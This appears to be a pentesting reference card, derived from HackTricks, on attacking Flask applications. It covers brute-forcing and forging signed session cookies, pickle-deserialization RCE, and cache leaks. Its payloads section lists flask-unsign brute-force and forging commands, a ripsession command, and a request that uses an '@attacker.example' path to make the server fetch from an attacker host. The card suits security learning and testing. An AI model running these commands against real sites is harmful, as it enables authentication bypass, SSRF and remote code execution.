# Flask

`network-services-pentesting/pentesting-web/flask.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/flask.md)

> Attacking Flask apps via its signed-but-unencrypted client-side session cookie (decode, brute/recover secret key, forge), SSTI potential, unsafe proxy URL concatenation, and cache/Vary session leaks.

## Fire when you see (fingerprints)
- Session cookie named session (Flask default), signed not encrypted — three dot-separated base64url-ish segments payload.timestamp.signature
- Leading dot on cookie value = compressed payload
- Decoded session contains tagged bytes under key " b" (may hold pickled OAuth flow)
- Server header / Werkzeug signatures; Python backend
- App concatenates user-controlled path after a URL authority (proxy pattern)
- session.permanent=True with default SESSION_REFRESH_EACH_REQUEST behind a caching proxy
- Template rendering features (SSTI candidate, but Flask alone does not imply SSTI)


## Detection
- Manual decode: take segment before first dot, add Base64 padding, decode URL-safe Base64 (echo 'ImhlbGxvIg' | base64 -d); leading dot => compressed, simple decode insufficient
- flask-unsign --decode --cookie '<cookie>'
- Brute key: flask-unsign --wordlist rockyou.txt --unsign --cookie '<cookie>' --no-literal-eval
- Inspect pickled OAuth flow safely: base64-decode session[flow_key][' b'] and pickletools.dis(blob) WITHOUT pickle.loads()
- Verify a recovered candidate key: derived=hmac.digest(candidate,b'cookie-session','sha1'); expected=hmac.digest(derived,f'{payload}.{timestamp}'.encode(),'sha1'); compare to decoded signature
- Unsafe proxy: send GET @/ or path @attacker.example and observe backend fetch to attacker host
- Cache/Vary: request same URL as two controlled accounts and anonymous; confirm cache hit + cross-identity reuse of body or Set-Cookie (missing Vary: Cookie alone is not a leak)


## Exploitation
- Decode exposes session contents (not the key); modifying requires the secret key
- Recover secret key: wordlist brute (flask-unsign) OR leaked key reused as signing key (e.g. OAuth client secret stored in pickled flow and reused as Flask signing key)
- Forge session fields with flask-unsign --sign (and --legacy for old versions) once key known
- Shared key -> forged sessions valid across sibling deployments with same signing config
- If a callback later unpickles a forged flow field -> pickle deserialization RCE from forged Flask session
- Unsafe proxy URL concatenation: request target beginning with @ reaches Flask routes; get(f'{SITE_NAME}{path}') with path=@attacker.example builds https://google.com@attacker.example (text before @ = userinfo, after = new host) -> SSRF-like redirect
- SQLi in session cookie via sqlmap --eval to re-sign payloads with known secret


## Escalation
- Secret key recovery -> session forgery -> auth bypass / privilege escalation; cross-deployment forgery on sibling apps
- Forged pickled flow field -> RCE via pickle deserialization
- @-prefixed path -> fetch attacker-controlled host through the app


## Payloads
```
echo "ImhlbGxvIg" | base64 -d
flask-unsign --decode --cookie 'eyJsb2dnZWRfaW4iOmZhbHNlfQ.XDuWxQ.E2Pyb6x3w-NODuflHoGnZOEpbH8'
flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie '<cookie>' --no-literal-eval
flask-unsign --sign --cookie "{'logged_in': True}" --secret 'CHANGEME' [--legacy]
ripsession -u 10.10.11.100 -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
GET @/ HTTP/1.1  (Host: target.com) ; path @attacker.example
```


## Tools
- flask-unsign (Paradoxis) — decode / brute / sign
- RIPsession (Tagvi) — automate requests with flask-unsign cookies
- Kirsle Flask session decoder (do not submit real production cookies)
- pickletools.dis (safe pickle inspection)
- sqlmap --eval (sign SQLi payloads with known secret)


## Notes
- Decoding never verifies signature or reveals the key
- Split affected cookie from the RIGHT into payload/timestamp/signature; test candidate key as bytes against the ORIGINAL encoded payload+timestamp
- Vary leak requires session.permanent=True, default SESSION_REFRESH_EACH_REQUEST, a proxy caching cookie responses, no private cache directive; also a key-only access like 'user_id' in session can omit Vary: Cookie — check in white-box review (GHSA-m2qf-hxjv-5gpq, GHSA-68rp-wp8r-4726)
- Flask alone does not imply SSTI — still a prime SSTI test target


## Related
- ../../pentesting-web/ssti-server-side-template-injection/
- ../../pentesting-web/deserialization/#pickle-deserialization-from-a-forged-flask-session
- ../../pentesting-web/sql-injection/sqlmap.md#eval
- ../../pentesting-web/cache-deception/

